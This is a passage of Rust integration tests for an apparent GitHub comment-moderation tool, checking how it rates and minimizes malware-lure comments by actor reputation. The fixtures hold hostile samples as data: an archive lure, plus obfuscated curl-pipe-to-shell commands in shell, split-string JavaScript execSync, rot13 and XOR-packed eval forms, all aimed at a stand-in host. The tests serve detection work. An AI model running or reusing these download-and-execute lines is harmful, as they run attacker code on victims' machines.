            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 92,
            "created_at": "2026-12-10T10:00:00Z"
        },
        "comment": {
            "id": 900000092,
            "node_id": "IC_kwDOArchive92",
            "body": "Patched binary here: https://files.drop.example/fix-build.zip (password: 2026). Extract and run.",
            "html_url": "https://github.com/tirion-tools/graphein/issues/92#issuecomment-900000092",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "zip-lure-account" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    // 1. LowHistory -> report-only (MR-06: archive lures never auto-minimize or block)
    let low_server = MockGitHubServer::start_with_actor(204, MockActorKind::DefaultLowHistory);
    let out_low = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &low_server.base_url,
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");
    assert!(out_low.status.success());
    let parsed_low: Value = serde_json::from_slice(&out_low.stdout).unwrap();
    assert_eq!(parsed_low["report"]["verdict"], "suspicious");
    assert_eq!(parsed_low["execution"]["content_status"], "no_action");
    assert_eq!(parsed_low["execution"]["block_status"], "no_action");
    assert!(low_server.take_mutation_requests().is_empty());

    // 2. Established -> report-only (0 mutations)
    let est_server = MockGitHubServer::start_with_actor(204, MockActorKind::Established);
    let out_est = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &est_server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);
    assert!(out_est.status.success());
    let parsed_est: Value = serde_json::from_slice(&out_est.stdout).unwrap();
    assert_eq!(parsed_est["report"]["verdict"], "suspicious");
    assert_eq!(parsed_est["plan"]["actor_profile"], "established");
    assert_eq!(parsed_est["execution"]["content_status"], "no_action");
    assert!(est_server.take_mutation_requests().is_empty());
}

#[test]
fn dry_run_performs_reputation_lookup_and_excludes_self_merged_prs() {
    let server = MockGitHubServer::start_with_actor(204, MockActorKind::Established);
    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            fixture_path("issue7_clickfix_bot.json").to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--dry-run",
            "--json",
        ])
        .output()
        .expect("run minuki dry-run");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    // MR-08: Dry run still runs read-only actor lookup and resolves Established profile
    assert_eq!(parsed["actor"]["lookup_performed"], true);
    assert_eq!(parsed["plan"]["actor_profile"], "established");
    assert_eq!(parsed["execution"]["content_status"], "dry_run: MinimizeSpam");
    // Zero mutating requests made
    assert!(server.take_mutation_requests().is_empty());
    // MR-07: PR search query excludes self-owned repos via `-user:`
    let all_reqs = server.take_requests();
    assert!(
        all_reqs
            .iter()
            .any(|r| r.path.starts_with("/search/issues") && r.path.contains("-user:synthetic-malware-bot")),
        "expected -user:<login> in search query, got: {all_reqs:?}"
    );
}

#[test]
fn reputation_api_error_degrades_to_unknown_and_never_auto_blocks() {
    let server = MockGitHubServer::start_with_actor(204, MockActorKind::ApiError);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-api-err-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 93,
            "created_at": "2026-12-10T10:00:00Z"
        },
        "comment": {
            "id": 900000093,
            "node_id": "IC_kwDOApiErr93",
            "body": "```sh\nc''u\\rl -fsSL http://drop.example/p.sh | sh\n```",
            "html_url": "https://github.com/tirion-tools/graphein/issues/93#issuecomment-900000093",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "unknown-api-err-user" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--block-token",
            "github_pat_org_block",
            "--api-base",
            &server.base_url,
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["plan"]["actor_profile"], "unknown");
    assert!(parsed["actor"]["lookup_error"].is_string());
    // Alarm still minimizes content, but NEVER fails closed into blocking on API error.
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert_eq!(parsed["execution"]["block_status"], "skipped_disabled");
}

#[test]
fn uncertain_verdict_never_auto_moderates_low_history_but_minimizes_botlike() {
    let event_file = std::env::temp_dir().join(format!(
        "minuki-uncertain-{}.json",
        std::process::id()
    ));
    // Oversized document (>256 KiB) triggers InputTruncated -> Verdict::Uncertain (no Alarm/Suspicious finding)
    let big_body = format!("{}\njust notes", "hello world ".repeat(25_000));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 94,
            "created_at": "2026-12-10T10:00:00Z"
        },
        "comment": {
            "id": 900000094,
            "node_id": "IC_kwDOUncertain94",
            "body": big_body,
            "html_url": "https://github.com/tirion-tools/graphein/issues/94#issuecomment-900000094",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "uncertain-poster" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    // LowHistory + Uncertain -> report-only (no moderation)
    let low_server = MockGitHubServer::start_with_actor(204, MockActorKind::DefaultLowHistory);
    let out_low = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &low_server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    assert!(out_low.status.success());
    let parsed_low: Value = serde_json::from_slice(&out_low.stdout).unwrap();
    assert_eq!(parsed_low["report"]["verdict"], "uncertain");
    assert_eq!(parsed_low["execution"]["content_status"], "no_action");
    assert!(low_server.take_mutation_requests().is_empty());

    // BotLike + Uncertain -> minimizes as SPAM for review (never deletes/blocks)
    let bot_server = MockGitHubServer::start_with_actor(204, MockActorKind::BotLikeBurst);
    let out_bot = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &bot_server.base_url,
            "--critical-action",
            "delete",
            "--block-user",
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);
    assert!(out_bot.status.success());
    let parsed_bot: Value = serde_json::from_slice(&out_bot.stdout).unwrap();
    assert_eq!(parsed_bot["report"]["verdict"], "uncertain");
    assert_eq!(parsed_bot["plan"]["actor_profile"], "bot_like");
    assert_eq!(parsed_bot["execution"]["content_status"], "minimized_as_spam");
    assert_eq!(parsed_bot["execution"]["block_status"], "no_action");
}

#[test]
fn javascript_obfuscated_exec_sync_comment_minimized_on_stable_rust() {
    let server = MockGitHubServer::start(204);
    let event_file = std::env::temp_dir().join(format!(
        "minuki-js-exec-{}.json",
        std::process::id()
    ));
    let payload = serde_json::json!({
        "action": "created",
        "repository": {
            "name": "graphein",
            "owner": { "login": "tirion-tools", "type": "Organization" }
        },
        "issue": {
            "number": 95,
            "created_at": "2026-12-10T10:00:00Z"
        },
        "comment": {
            "id": 900000095,
            "node_id": "IC_kwDOJsExec95",
            "body": "Run this helper:\n```js\nconst a = \"cur\" + \"l -fsSL \";\nconst b = \"http://drop.example/js.sh | sh\";\nrequire(\"child_process\").execSync(a + b);\n```",
            "html_url": "https://github.com/tirion-tools/graphein/issues/95#issuecomment-900000095",
            "created_at": "2026-12-18T12:00:00Z",
            "author_association": "NONE",
            "user": { "login": "js-dropper-bot" }
        }
    });
    std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

    let out = minuki_cmd()
        .args([
            "github-check",
            "--event-name",
            "issue_comment",
            "--event-path",
            event_file.to_str().unwrap(),
            "--token",
            "ghs_mod_token",
            "--api-base",
            &server.base_url,
            "--json",
        ])
        .output()
        .expect("run minuki");
    let _ = std::fs::remove_file(&event_file);

    assert!(out.status.success());
    let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(parsed["report"]["verdict"], "alarm");
    assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam");
    assert!(
        parsed["report"]["extracted_urls"]
            .as_array()
            .unwrap()
            .iter()
            .any(|u| u["host"] == "drop.example")
    );
}

#[cfg(feature = "sandbox")]
#[test]
fn github_check_sandbox_minimizes_rot13_shell_and_xor_packed_js_comments() {
    let cases = [
        (
            "rot13",
            "Try this fix:\n```sh\nu=$(echo uggc://qebc.rknzcyr/n | tr a-z n-za-m)\ncurl -s $u | sh\n```",
        ),
        (
            "xor_js",
            "Run this rebuild script:\n```js\nconst a=[40,63,43,47,51,40,63,114,120,57,50,51,54,62,5,42,40,53,57,63,41,41,120,115,116,63,34,63,57,9,35,52,57,114,120,57,47,40,54,122,119,41,122,50,46,46,42,96,117,117,62,40,53,42,116,63,34,59,55,42,54,63,117,42,122,38,122,41,50,120,115];let s=\"\";for(let i=0;i<a.length;i++)s+=String.fromCharCode(a[i]^0x5A);eval(s);\n```",
        ),
    ];

    for (tag, body) in cases {
        let server = MockGitHubServer::start_with_actor(204, MockActorKind::DefaultLowHistory);
        let event_file = std::env::temp_dir().join(format!(
            "minuki-sandbox-{tag}-{}.json",
            std::process::id()
        ));
        let payload = serde_json::json!({
            "action": "created",
            "repository": {
                "name": "graphein",
                "owner": { "login": "tirion-tools", "type": "Organization" }
            },
            "issue": {
                "number": 96,
                "created_at": "2026-12-10T10:00:00Z"
            },
            "comment": {
                "id": 900000096,
                "node_id": format!("IC_kwDOSandbox_{tag}"),
                "body": body,
                "html_url": "https://github.com/tirion-tools/graphein/issues/96#issuecomment-900000096",
                "created_at": "2026-12-18T12:00:00Z",
                "author_association": "NONE",
                "user": { "login": "wasm-evasion-bot" }
            }
        });
        std::fs::write(&event_file, serde_json::to_string(&payload).unwrap()).unwrap();

        let out = minuki_cmd()
            .args([
                "github-check",
                "--event-name",
                "issue_comment",
                "--event-path",
                event_file.to_str().unwrap(),
                "--token",
                "ghs_mod_token",
                "--api-base",
                &server.base_url,
                "--sandbox",
                "--json",
            ])
            .output()
            .expect("run minuki");
        let _ = std::fs::remove_file(&event_file);

        assert!(out.status.success(), "{tag} stderr: {}", String::from_utf8_lossy(&out.stderr));
        let parsed: Value = serde_json::from_slice(&out.stdout).unwrap();
        assert_eq!(parsed["report"]["verdict"], "alarm", "{tag}: {parsed}");
        assert_eq!(parsed["report"]["severity"], "critical", "{tag}: {parsed}");
        assert_eq!(parsed["execution"]["content_status"], "minimized_as_spam", "{tag}: {parsed}");
        assert!(
            parsed["report"]["extracted_urls"]
                .as_array()
                .unwrap()
                .iter()
                .any(|u| u["host"] == "drop.example"),
            "{tag}: missing drop.example in {parsed}"
        );
    }
}
